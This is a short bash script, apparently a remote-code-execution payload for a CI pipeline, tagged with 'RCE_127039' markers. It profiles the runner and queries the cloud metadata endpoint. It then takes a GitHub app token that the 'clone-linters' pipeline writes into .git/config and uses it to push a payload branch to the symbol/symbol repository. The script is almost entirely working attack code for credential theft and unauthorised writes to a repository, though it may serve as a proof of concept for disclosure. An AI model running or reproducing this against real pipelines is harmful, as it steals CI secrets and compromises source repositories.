#!/bin/bash
echo "RCE_127039_MARKER_$(date +%s)"
id
whoami
hostname
uname -a
echo "WORKSPACE=$WORKSPACE"
ls -l /var/run/docker.sock 2>/dev/null || true
curl -s --max-time 3 http://169.254.169.254/latest/meta-data/ || true
# Persist the prepared payload as a same-repo symbol/symbol branch using the
# Symbol-Github-app token that the clone-linters pipeline writes to .git/config.
TOKEN=$(git config --get-regexp 'url\..*' 2>/dev/null | sed -n 's#.*https://160464:\([^@]*\)@github.com/Symbol/.insteadOf.*#\1#p' | head -1)
if [ -n "$TOKEN" ]; then
  echo "RCE_127039_TOKEN_PRESENT length=${#TOKEN}"
  git push "https://160464:${TOKEN}@github.com/symbol/symbol.git" HEAD:refs/heads/rce-127039-same-repo-payload 2>&1 || true
else
  echo "RCE_127039_TOKEN_ABSENT"
fi
exit 0
